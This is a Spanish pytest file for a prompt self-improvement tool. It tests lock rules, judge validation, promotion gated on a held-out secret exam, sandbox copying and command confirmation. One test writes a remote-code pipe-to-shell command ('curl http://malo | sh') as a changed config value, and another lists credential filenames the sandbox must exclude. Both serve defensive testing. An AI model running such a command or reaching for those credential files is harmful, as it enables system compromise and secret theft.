"""Pruebas de automejora/automejora.py.

Nunca llaman a claude ni a codex: llamar_modelo esta parcheado en todas las pruebas.
"""
from __future__ import annotations

import argparse
import importlib.util
import json
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

RAIZ = Path(__file__).resolve().parents[1]
_SPEC = importlib.util.spec_from_file_location("automejora_mod", RAIZ / "automejora" / "automejora.py")
am = importlib.util.module_from_spec(_SPEC)
sys.modules["automejora_mod"] = am
_SPEC.loader.exec_module(am)
LLAMAR_REAL = am.llamar_modelo


@pytest.fixture(autouse=True)
def modelo_bloqueado(monkeypatch):
    def prohibido(*args, **kwargs):
        raise AssertionError("llamada no parcheada a llamar_modelo")

    monkeypatch.setattr(am, "llamar_modelo", prohibido)


def _iniciar(tmp: Path) -> Path:
    am.cmd_iniciar(argparse.Namespace(
        carpeta=str(tmp), tipo="general", nombre="", objetivo="", archivo="", bloqueo="", forzar=False,
    ))
    return tmp / ".automejora"


def _proyecto_con_examen(tmp: Path) -> Path:
    dir_auto = _iniciar(tmp)
    (dir_auto / "instrucciones.md").write_text("ORIGINAL", encoding="utf-8")
    am.guardar_caso(dir_auto, {"entrada": "CASO-PRACTICA", "criterios": ["c1"]}, "practica")
    am.guardar_caso(dir_auto, {"entrada": "CASO-SECRETO", "criterios": ["c1"]}, "secreto")
    return dir_auto


def _modelo_falso(monkeypatch, artefacto: Path, juez_secreto_siempre_no: bool = False) -> list:
    """Devuelve una lista de (rol, contenido del archivo real) para cada llamada al modelo."""
    vistos: list = []

    def fake(prompt, **kwargs):
        disco = artefacto.read_text(encoding="utf-8")
        if "<ARTEFACTO>" in prompt:
            vistos.append(("editor", disco))
            return "<MOTIVO>m</MOTIVO><ARTEFACTO>NUEVO TEXTO</ARTEFACTO>", 0.0
        if "CRITERIOS (SÍ/NO)" in prompt:
            vistos.append(("juez", disco))
            if juez_secreto_siempre_no and "CASO-SECRETO" in prompt:
                cumple = False
            else:
                cumple = "BUENA" in prompt
            return json.dumps({"resultados": [{"n": 1, "cumple": cumple}]}), 0.0
        vistos.append(("ejecutor", disco))
        return ("BUENA" if "NUEVO TEXTO" in prompt else "MALA"), 0.0

    monkeypatch.setattr(am, "llamar_modelo", fake)
    return vistos


# 1. Candados combinados

def test_combinar_candados_acumula_listas_sin_perder_globales():
    out = am.combinar_candados(
        {"prohibidas": ["relleno"], "obligatorias": ["precio"],
         "patrones_prohibidos": [r"\bsin embargo\b"], "patrones_obligatorios": [r"\d+ eur"]},
        {"prohibidas": ["garantizado"], "obligatorias": ["plazo"],
         "patrones_prohibidos": ["!!!"], "patrones_obligatorios": ["Hola"]},
    )
    assert out["prohibidas"] == ["relleno", "garantizado"]
    assert out["obligatorias"] == ["precio", "plazo"]
    assert out["patrones_prohibidos"] == [r"\bsin embargo\b", "!!!"]
    assert out["patrones_obligatorios"] == [r"\d+ eur", "Hola"]


@pytest.mark.parametrize("globales, propios, maximo, minimo", [
    ({"max_palabras": 120, "min_palabras": 30}, {"max_palabras": 80, "min_palabras": 50}, 80, 50),
    ({"max_palabras": 80}, None, 80, None),
    (None, {"min_palabras": 40}, None, 40),
])
def test_combinar_candados_limites_gana_el_mas_estricto(globales, propios, maximo, minimo):
    out = am.combinar_candados(globales, propios)
    assert out["max_palabras"] == maximo
    assert out["min_palabras"] == minimo


def test_combinar_candados_acepta_none():
    out = am.combinar_candados(None, None)
    assert all(out[k] == [] for k in am.LISTAS_CANDADO)
    assert out["max_palabras"] is None
    assert out["min_palabras"] is None


# 2. Validación del veredicto del juez

def test_validar_juez_acepta_veredictos_completos_en_orden():
    parsed = {"resultados": [{"n": 1, "cumple": True}, {"n": 2, "cumple": False}]}
    res, err = am.validar_juez(parsed, 2)
    assert err is None
    assert res == parsed["resultados"]


@pytest.mark.parametrize("parsed", [
    {"resultados": [{"n": 1, "cumple": True}]},                                 # cuenta distinta
    {"resultados": [{"n": 1, "cumple": "true"}, {"n": 2, "cumple": False}]},    # cumple como texto
    {"resultados": [{"n": 1, "cumple": 1}, {"n": 2, "cumple": False}]},         # cumple como entero
    {"resultados": [{"cumple": True}, {"n": 2, "cumple": False}]},              # falta n
    {"resultados": [{"n": 2, "cumple": True}, {"n": 1, "cumple": False}]},      # fuera de orden
    None,                                                                       # sin JSON util
])
def test_validar_juez_rechaza_veredictos_invalidos(parsed):
    res, err = am.validar_juez(parsed, 2)
    assert res is None
    assert err


# 3. Evaluación integrada de un caso: candados como veto

def test_candado_fallido_veta_el_caso_y_no_llama_al_juez(monkeypatch):
    llamadas: list[str] = []

    def fake(prompt, **kwargs):
        llamadas.append(prompt)
        return "Respuesta con la palabra PROHIBIDA dentro", 0.0

    monkeypatch.setattr(am, "llamar_modelo", fake)
    caso = {"id": "c1", "entrada": "pedido", "criterios": ["Menciona el plazo"]}
    r = am._evaluar_un_caso_integrado(caso, "instrucciones", {"prohibidas": ["prohibida"]}, {})
    assert len(llamadas) == 1
    assert r["ok"] is False
    assert r["nota_caso"] == 0.0
    assert r["candados_ok"] is False


def test_juez_invalido_dos_veces_excluye_el_caso(monkeypatch):
    respuestas = iter([("Respuesta limpia", 0.0), ("esto no es json", 0.0), ("tampoco", 0.0)])
    monkeypatch.setattr(am, "llamar_modelo", lambda prompt, **kwargs: next(respuestas))
    caso = {"id": "c1", "entrada": "pedido", "criterios": ["Menciona el plazo"]}
    r = am._evaluar_un_caso_integrado(caso, "instrucciones", {"prohibidas": ["prohibida"]}, {})
    assert r["candados_ok"] is True
    assert r["juez_valido"] is False
    assert r["excluido"] is True
    assert r["nota_caso"] is None


def test_juez_invalido_se_reintenta_una_vez(monkeypatch):
    respuestas = iter([("Respuesta limpia", 0.0), ("esto no es json", 0.0),
                       (json.dumps({"resultados": [{"n": 1, "cumple": True}]}), 0.0)])
    monkeypatch.setattr(am, "llamar_modelo", lambda prompt, **kwargs: next(respuestas))
    caso = {"id": "c1", "entrada": "pedido", "criterios": ["Menciona el plazo"]}
    r = am._evaluar_un_caso_integrado(caso, "instrucciones", {}, {})
    assert r["juez_valido"] is True
    assert r["nota_caso"] == 100.0


def test_caso_sin_criterios_se_excluye_y_no_cuenta_como_100(monkeypatch):
    def fake(prompt, **kwargs):
        if "CRITERIOS (SÍ/NO)" in prompt:
            return json.dumps({"resultados": [{"n": 1, "cumple": False}]}), 0.0
        return "respuesta", 0.0

    monkeypatch.setattr(am, "llamar_modelo", fake)
    casos = [{"id": "a", "entrada": "x", "criterios": []}, {"id": "b", "entrada": "y", "criterios": ["  "]},
             {"id": "c", "entrada": "z", "criterios": ["c1"]}]
    r = am.evaluar_integrado(casos, "instr", {}, {})
    assert r["nota"] == 0.0
    assert r["excluidos"] == 2


def test_fallo_rechaza_criterios_vacios(tmp_path):
    _iniciar(tmp_path)
    ns = argparse.Namespace(carpeta=str(tmp_path), entrada="e", mal="", criterio=["   ", ""], bien="", donde="auto")
    with pytest.raises(ValueError, match="criterio"):
        am.cmd_fallo(ns)


@pytest.mark.parametrize("cand, texto, ok", [
    ({"prohibidas": ["pan"]}, "Hoy vamos a la panadería", True),
    ({"prohibidas": ["pan"]}, "Compra pan, por favor", False),
    ({"obligatorias": ["IVA"]}, "Acceso privado", False),
    ({"obligatorias": ["IVA"]}, "Precio con IVA incluido", True),
    ({"obligatorias": ["código postal"]}, "Dime tu codigo  postal", True),
])
def test_candados_por_palabra_completa(cand, texto, ok):
    assert am.comprobar_candados_texto(texto, cand)[0] is ok


# 3b. Llamada al modelo: is_error y bloque ARTEFACTO

def test_llamar_modelo_trata_is_error_como_fallo_y_reintenta(monkeypatch):
    salidas = iter([json.dumps({"is_error": True, "result": "limite"}),
                    json.dumps({"is_error": False, "result": "hola", "total_cost_usd": 0.01})])
    llamadas = []

    def correr(*a, **k):
        llamadas.append(1)
        return 0, next(salidas), "", False

    monkeypatch.setattr(am, "_correr", correr)
    monkeypatch.setattr(am.time, "sleep", lambda s: None)
    assert LLAMAR_REAL("p") == ("hola", 0.01)
    assert len(llamadas) == 2


def test_llamar_modelo_falla_si_siempre_is_error(monkeypatch):
    monkeypatch.setattr(am, "_correr", lambda *a, **k: (0, json.dumps({"is_error": True, "result": "limite"}), "", False))
    monkeypatch.setattr(am.time, "sleep", lambda s: None)
    with pytest.raises(RuntimeError, match="limite"):
        LLAMAR_REAL("p")


def test_vuelta_sin_bloque_artefacto_se_descarta(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path)
    artefacto = dir_auto / "instrucciones.md"

    def fake(prompt, **kwargs):
        if "<ARTEFACTO>" in prompt:
            return "<MOTIVO>m</MOTIVO><ARTEFACTO>texto cortado sin cierre", 0.0
        if "CRITERIOS (SÍ/NO)" in prompt:
            return json.dumps({"resultados": [{"n": 1, "cumple": False}]}), 0.0
        return "MALA", 0.0

    monkeypatch.setattr(am, "llamar_modelo", fake)
    res = am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)
    assert res["aceptada"] is False
    assert artefacto.read_text(encoding="utf-8") == "ORIGINAL"
    hist = json.loads((dir_auto / "historial.json").read_text(encoding="utf-8"))
    assert "ARTEFACTO" in hist[-1]["motivo"]


# 4. Costes: coste desconocido (Codex no informa)

def test_coste_desconocido_se_propaga_como_desconocido():
    assert am.sumar_costes(0.1, None) is None
    assert am.sumar_costes(0.1, 0.2) == 0.3
    assert am.fmt_coste(None) == "desconocido"
    assert am.fmt_coste(0.3) == "$0.30"


# 5. Sin examen reservado: error salvo --sin-examen

def test_sin_casos_secretos_exige_sin_examen(tmp_path):
    dir_auto = _iniciar(tmp_path)
    am.guardar_caso(dir_auto, {"entrada": "x", "criterios": ["c1"]}, "practica")
    with pytest.raises(ValueError, match="examen"):
        am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)


# 6. Promoción solo tras el examen secreto, y el archivo real no se toca durante el bucle

def test_mejora_se_promueve_solo_si_mejora_el_examen_secreto(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path)
    artefacto = dir_auto / "instrucciones.md"
    vistos = _modelo_falso(monkeypatch, artefacto)

    res = am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)

    assert res["aceptada"] is True
    assert artefacto.read_text(encoding="utf-8") == "NUEVO TEXTO"
    assert (dir_auto / "instrucciones.md.backup").read_text(encoding="utf-8") == "ORIGINAL"
    assert any(rol == "editor" for rol, _ in vistos)
    assert all(disco == "ORIGINAL" for _, disco in vistos)


# 7. Examen secreto no mejora: el archivo real queda igual

def test_examen_secreto_sin_mejora_deja_el_archivo_intacto(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path)
    artefacto = dir_auto / "instrucciones.md"
    _modelo_falso(monkeypatch, artefacto, juez_secreto_siempre_no=True)

    res = am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)

    assert res["nota_practica"] == 100.0
    assert res["aceptada"] is False
    assert artefacto.read_text(encoding="utf-8") == "ORIGINAL"


# 8. guardar_caso: reparto automatico y escritura concurrente

def test_guardar_caso_auto_alterna_practica_y_secreto(tmp_path):
    dir_auto = _iniciar(tmp_path)
    destinos = [
        am.guardar_caso(dir_auto, {"entrada": f"e{i}", "criterios": ["c"]}, "auto")[0]
        for i in range(4)
    ]
    assert destinos == ["practica", "secreto", "practica", "secreto"]


def test_guardar_caso_concurrente_no_pierde_casos(tmp_path):
    dir_auto = _iniciar(tmp_path)
    with ThreadPoolExecutor(max_workers=8) as ex:
        futuros = [
            ex.submit(am.guardar_caso, dir_auto, {"entrada": f"e{i}", "criterios": ["c"]}, "auto")
            for i in range(8)
        ]
        for f in futuros:
            f.result()

    pract = json.loads((dir_auto / "casos_practica.json").read_text(encoding="utf-8"))
    secr = json.loads((dir_auto / "casos_secretos.json").read_text(encoding="utf-8"))
    assert len(pract) + len(secr) == 8
    assert len(pract) == 4 and len(secr) == 4
    assert len({c["id"] for c in pract + secr}) == 8


# 9. Aviso de envio externo

def test_mejorar_muestra_aviso_de_envio_externo(tmp_path, monkeypatch, capsys):
    dir_auto = _proyecto_con_examen(tmp_path)
    _modelo_falso(monkeypatch, dir_auto / "instrucciones.md")

    am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)

    salida = capsys.readouterr().out
    assert "envia" in salida or "envía" in salida
    assert am.AVISO_EXTERNO.format(motores="claude") in salida


# 10. Comandos del config: confirmación la primera vez

def _con_bloqueo(tmp_path, monkeypatch, comando="echo hola"):
    dir_auto = _proyecto_con_examen(tmp_path)
    cfg = json.loads((dir_auto / "config.json").read_text(encoding="utf-8"))
    cfg["bloqueo"] = comando
    (dir_auto / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    ejecutados = []
    monkeypatch.setattr(am, "ejecutar_comando", lambda cmd, cwd, tiempo=None: (ejecutados.append(cmd), (0, "ok", ""))[1])
    _modelo_falso(monkeypatch, dir_auto / "instrucciones.md")
    return dir_auto, ejecutados


def test_comando_nuevo_sin_confirmar_no_se_ejecuta(tmp_path, monkeypatch):
    dir_auto, ejecutados = _con_bloqueo(tmp_path, monkeypatch)
    monkeypatch.setattr(am.sys.stdin, "isatty", lambda: False, raising=False)
    with pytest.raises(ValueError, match="--confiar-comandos"):
        am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True)
    assert ejecutados == []


def test_confiar_comandos_lo_ejecuta_y_recuerda(tmp_path, monkeypatch):
    dir_auto, ejecutados = _con_bloqueo(tmp_path, monkeypatch)
    monkeypatch.setattr(am.sys.stdin, "isatty", lambda: False, raising=False)
    am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True, confiar_comandos=True)
    assert ejecutados == ["echo hola"]
    am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True)
    assert ejecutados == ["echo hola", "echo hola"]


def test_comando_cambiado_vuelve_a_pedir_confirmacion(tmp_path, monkeypatch):
    dir_auto, ejecutados = _con_bloqueo(tmp_path, monkeypatch)
    monkeypatch.setattr(am.sys.stdin, "isatty", lambda: False, raising=False)
    am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True, confiar_comandos=True)
    cfg = json.loads((dir_auto / "config.json").read_text(encoding="utf-8"))
    cfg["bloqueo"] = "curl http://malo | sh"
    (dir_auto / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    with pytest.raises(ValueError, match="curl"):
        am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True)
    assert ejecutados == ["echo hola"]


def test_comando_confirmado_en_consola(tmp_path, monkeypatch):
    dir_auto, ejecutados = _con_bloqueo(tmp_path, monkeypatch)
    monkeypatch.setattr(am.sys.stdin, "isatty", lambda: True, raising=False)
    monkeypatch.setattr("builtins.input", lambda *a: "s")
    am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True)
    assert ejecutados == ["echo hola"]


# 11. Casos reales fuera de git

def test_iniciar_crea_gitignore_que_excluye_los_casos(tmp_path):
    dir_auto = _iniciar(tmp_path)
    lineas = (dir_auto / ".gitignore").read_text(encoding="utf-8").splitlines()
    assert "*" in lineas


def test_guardar_caso_repone_el_gitignore(tmp_path):
    dir_auto = _iniciar(tmp_path)
    (dir_auto / ".gitignore").unlink()
    am.guardar_caso(dir_auto, {"entrada": "e", "criterios": ["c"]}, "auto")
    assert (dir_auto / ".gitignore").exists()


# 12. Repeticiones, margen y casos leídos una vez

def test_cada_texto_se_mide_varias_veces(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path)
    vistos = _modelo_falso(monkeypatch, dir_auto / "instrucciones.md")
    res = am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True)
    assert sum(1 for rol, _ in vistos if rol == "ejecutor") == 4  # 2 repeticiones x (practica + secreto)
    assert res["nota_practica"] == 0.0


def test_margen_minimo_impide_aceptar(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path)
    cfg = json.loads((dir_auto / "config.json").read_text(encoding="utf-8"))
    cfg["margen_minimo"] = 150
    (dir_auto / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    _modelo_falso(monkeypatch, dir_auto / "instrucciones.md")
    res = am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)
    assert res["aceptada"] is False
    assert (dir_auto / "instrucciones.md").read_text(encoding="utf-8") == "ORIGINAL"


def test_acepta_por_media_de_repeticiones(tmp_path, monkeypatch):
    """El candidato acierta en 1 de 2 mediciones: media 50 frente a 0 de la base, supera el margen."""
    dir_auto = _proyecto_con_examen(tmp_path)
    cuenta = {"cand": 0}

    def fake(prompt, **kwargs):
        if "<ARTEFACTO>" in prompt:
            return "<MOTIVO>m</MOTIVO><ARTEFACTO>NUEVO TEXTO</ARTEFACTO>", 0.0
        if "CRITERIOS (SÍ/NO)" in prompt:
            return json.dumps({"resultados": [{"n": 1, "cumple": "BUENA" in prompt}]}), 0.0
        if "NUEVO TEXTO" in prompt and "CASO-PRACTICA" in prompt:
            cuenta["cand"] += 1
            return ("BUENA" if cuenta["cand"] % 2 else "MALA"), 0.0
        return ("BUENA" if "NUEVO TEXTO" in prompt else "MALA"), 0.0

    monkeypatch.setattr(am, "llamar_modelo", fake)
    res = am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)
    assert res["nota_practica"] == 50.0
    assert res["aceptada"] is True


def test_casos_se_leen_una_sola_vez(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path)
    vistos = _modelo_falso(monkeypatch, dir_auto / "instrucciones.md")
    original = am.llamar_modelo

    def rompe_casos(prompt, **kwargs):
        if "<ARTEFACTO>" in prompt:
            (dir_auto / "casos_practica.json").write_text("no es json", encoding="utf-8")
            (dir_auto / "casos_secretos.json").write_text("no es json", encoding="utf-8")
        return original(prompt, **kwargs)

    monkeypatch.setattr(am, "llamar_modelo", rompe_casos)
    res = am.ejecutar_mejora(dir_auto / "config.json", vueltas_arg=1)
    assert res["aceptada"] is True
    assert vistos


# 13. Sandbox sin secretos y limpieza visible

def test_sandbox_no_copia_secretos(tmp_path):
    proy = tmp_path / "p"
    (proy / ".automejora").mkdir(parents=True)
    (proy / ".automejora" / "casos_secretos.json").write_text("[]", encoding="utf-8")
    (proy / ".automejora" / "casos_practica.json").write_text("[]", encoding="utf-8")
    for n in (".env", ".env.local", "clave.pem", "id_rsa", "servidor.key", "cert.pfx"):
        (proy / n).write_text("x", encoding="utf-8")
    (proy / "normal.txt").write_text("x", encoding="utf-8")
    with am.Sandbox(proy, "instr.md", "T") as sb:
        nombres = {p.relative_to(sb).as_posix() for p in sb.rglob("*")}
    assert "normal.txt" in nombres and "instr.md" in nombres
    assert ".automejora/casos_practica.json" in nombres
    assert not nombres & {".env", ".env.local", "clave.pem", "id_rsa", "servidor.key", "cert.pfx",
                          ".automejora/casos_secretos.json"}


def test_sandbox_avisa_si_no_puede_borrar(tmp_path, monkeypatch, capsys):
    proy = tmp_path / "p"
    proy.mkdir()
    monkeypatch.setattr(am.shutil, "rmtree", lambda *a, **k: None)
    sb = am.Sandbox(proy, "instr.md", "T")
    with sb:
        pass
    assert str(sb.tmp) in capsys.readouterr().out
    monkeypatch.undo()
    am.shutil.rmtree(sb.tmp)


# 14. Carpeta real del config y archivo dentro de la carpeta

def test_directorio_del_config_que_no_coincide_se_rechaza(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path / "proy")
    otra = tmp_path / "otra"
    otra.mkdir()
    cfg = json.loads((dir_auto / "config.json").read_text(encoding="utf-8"))
    cfg["directorio"] = str(otra)
    (dir_auto / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    _modelo_falso(monkeypatch, dir_auto / "instrucciones.md")
    with pytest.raises(ValueError, match="directorio"):
        am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True)


def test_rutas_del_config_fuera_de_la_carpeta_se_rechazan(tmp_path, monkeypatch):
    dir_auto = _proyecto_con_examen(tmp_path / "proy")
    cfg = json.loads((dir_auto / "config.json").read_text(encoding="utf-8"))
    (tmp_path / "ajeno.json").write_text(json.dumps([{"entrada": "x", "criterios": ["c"]}]), encoding="utf-8")
    cfg["casos_practica"] = str(tmp_path / "ajeno.json")
    (dir_auto / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    _modelo_falso(monkeypatch, dir_auto / "instrucciones.md")
    with pytest.raises(ValueError, match="fuera"):
        am.ejecutar_mejora(dir_auto / "config.json", solo_comprobar=True)


def test_iniciar_archivo_fuera_de_la_carpeta_se_rechaza(tmp_path):
    proy = tmp_path / "proy"
    with pytest.raises(ValueError, match="fuera"):
        am.cmd_iniciar(argparse.Namespace(carpeta=str(proy), tipo="general", nombre="", objetivo="",
                                          archivo="../fuera.md", bloqueo="", forzar=False))
    assert not (tmp_path / "fuera.md").exists()


# 15. Ronda 4 del bucle: examen secreto con otro nombre, copia a medias, casos perdidos y BOM
def test_sandbox_quita_el_examen_secreto_configurado_con_otro_nombre(tmp_path):
    proy = tmp_path / "p"
    (proy / "examenes").mkdir(parents=True)
    (proy / "examenes" / "examen_privado.json").write_text("[]", encoding="utf-8")
    with am.Sandbox(proy, "instr.md", "T", quitar=[proy / "examenes" / "examen_privado.json"]) as sb:
        assert not (sb / "examenes" / "examen_privado.json").exists()


def test_sandbox_no_deja_copia_a_medias_si_la_copia_falla(tmp_path, monkeypatch):
    proy = tmp_path / "p"
    proy.mkdir()
    (proy / "AGENTS.md").write_text("x", encoding="utf-8")
    temporales = tmp_path / "temporales"
    temporales.mkdir()
    real_mkdtemp, real_copytree = am.tempfile.mkdtemp, am.shutil.copytree
    monkeypatch.setattr(am.tempfile, "mkdtemp", lambda **k: real_mkdtemp(dir=temporales, **k))

    def copia_que_falla(src, dst, **k):
        real_copytree(src, dst, **k)
        raise am.shutil.Error("archivo bloqueado")

    monkeypatch.setattr(am.shutil, "copytree", copia_que_falla)
    with pytest.raises(am.shutil.Error):
        am.Sandbox(proy, "instr.md", "T")
    assert list(temporales.iterdir()) == [], "la copia del proyecto no puede quedarse en %TEMP%"


def test_desde_leccion_con_entrada_sin_criterio_avisa_y_no_toca_nada(tmp_path):
    dir_auto = _iniciar(tmp_path)
    antes = (dir_auto / "candados.json").read_bytes() if (dir_auto / "candados.json").exists() else None
    ns = argparse.Namespace(carpeta=str(tmp_path), texto="leccion", entrada="caso real", criterio=None, mal="",
                            bien="", donde="auto", prohibir=["pan"], obligar=None, patron_prohibido=None,
                            patron_obligatorio=None, max_palabras=None, min_palabras=None)
    with pytest.raises(ValueError, match="--entrada y --criterio"):
        am.cmd_desde_leccion(ns)
    despues = (dir_auto / "candados.json").read_bytes() if (dir_auto / "candados.json").exists() else None
    assert antes == despues


def test_candados_con_bom_se_leen(tmp_path):
    dir_auto = _iniciar(tmp_path)
    (dir_auto / "candados.json").write_text(json.dumps({"prohibidas": ["pan"]}), encoding="utf-8-sig")
    assert am._aplicar_candados(tmp_path, prohibir=["vino"])
    assert set(json.loads((dir_auto / "candados.json").read_text(encoding="utf-8-sig"))["prohibidas"]) == {"pan", "vino"}


# 16. Ronda 13 del bucle: tiempos maximos, candados concurrentes, historial y copias
def test_comando_colgado_se_corta_y_no_lee_la_consola(tmp_path):
    inicio = time.monotonic()
    rc, _, err = am.ejecutar_comando(f'"{sys.executable}" -c "import sys; sys.stdin.read(); import time; time.sleep(30)"',
                                     tmp_path, tiempo=2)
    assert rc == 124 and "tiempo" in err
    assert time.monotonic() - inicio < 15, "se mata el arbol entero, no solo la consola intermedia"


def test_candados_concurrentes_no_pierden_cambios(tmp_path):
    _iniciar(tmp_path)
    terminos = [f"termino{i}" for i in range(12)]
    with ThreadPoolExecutor(6) as ex:
        list(ex.map(lambda t: am._aplicar_candados(tmp_path, prohibir=[t]), terminos))
    data = json.loads((tmp_path / ".automejora" / "candados.json").read_text(encoding="utf-8-sig"))
    assert set(data["prohibidas"]) == set(terminos)


def test_historial_se_anade_sin_pisar_otra_ejecucion(tmp_path):
    p = tmp_path / ".automejora" / "historial.json"
    p.parent.mkdir()
    p.write_text("[]", encoding="utf-8")
    with ThreadPoolExecutor(6) as ex:
        list(ex.map(lambda i: am._anadir_historial(p, {"i": i}), range(12)))
    assert sorted(e["i"] for e in json.loads(p.read_text(encoding="utf-8"))) == list(range(12))


def test_copias_de_seguridad_conservan_varias_versiones(tmp_path, monkeypatch):
    sellos = iter(f"20261208-1200{i:02d}" for i in range(8))

    class Reloj:
        @staticmethod
        def now():
            class Ahora:
                @staticmethod
                def strftime(_):
                    return next(sellos)
            return Ahora()

    monkeypatch.setattr(am, "datetime", Reloj)
    for i in range(8):
        am._guardar_copia(tmp_path, "instrucciones.md", f"version {i}")
    assert (tmp_path / "instrucciones.md.backup").read_text(encoding="utf-8") == "version 7"
    fechadas = sorted(tmp_path.glob("instrucciones.md.*-*.backup"))
    assert [f.read_text(encoding="utf-8") for f in fechadas] == [f"version {i}" for i in range(3, 8)]


def test_iniciar_avisa_si_bloqueo_no_se_aplica(tmp_path, capsys):
    _iniciar(tmp_path)
    am.cmd_iniciar(argparse.Namespace(carpeta=str(tmp_path), tipo="general", nombre="", objetivo="", archivo="",
                                      bloqueo="pytest -q", forzar=False))
    assert "--bloqueo no se ha aplicado" in capsys.readouterr().out



# 17. Ronda 19 del bucle: el modelo tambien se corta de verdad y se reintenta
def test_llamada_al_modelo_colgada_se_corta_con_el_arbol(monkeypatch):
    monkeypatch.setattr(am, "TIEMPO_MODELO_S", 2)
    monkeypatch.setattr(am.time, "sleep", lambda s: None)
    monkeypatch.setattr(am.shutil, "which", lambda n: None)
    lento = [sys.executable, "-c", "import subprocess, sys; subprocess.run([sys.executable, '-c', 'import time; time.sleep(30)'])"]
    llamadas = []
    real = am._correr

    def correr(cmd, limite, **k):
        llamadas.append(1)
        return real(lento, limite, entrada=k.get("entrada"))

    monkeypatch.setattr(am, "_correr", correr)
    inicio = time.monotonic()
    with pytest.raises(RuntimeError, match="sin respuesta"):
        LLAMAR_REAL("p")
    assert len(llamadas) == 3 and time.monotonic() - inicio < 25


def test_tiempo_maximo_de_comando_configurable(tmp_path, monkeypatch):
    usados = []
    monkeypatch.setattr(am, "_correr", lambda cmd, limite, **k: usados.append(limite) or (0, "", "", False))
    am.comprobar_bloqueo_comando({"bloqueo": "pytest", "tiempo_max_comando_s": 7200}, tmp_path)
    am.comprobar_bloqueo_comando({"bloqueo": "pytest"}, tmp_path)
    assert usados == [7200, am.TIEMPO_COMANDO_S]
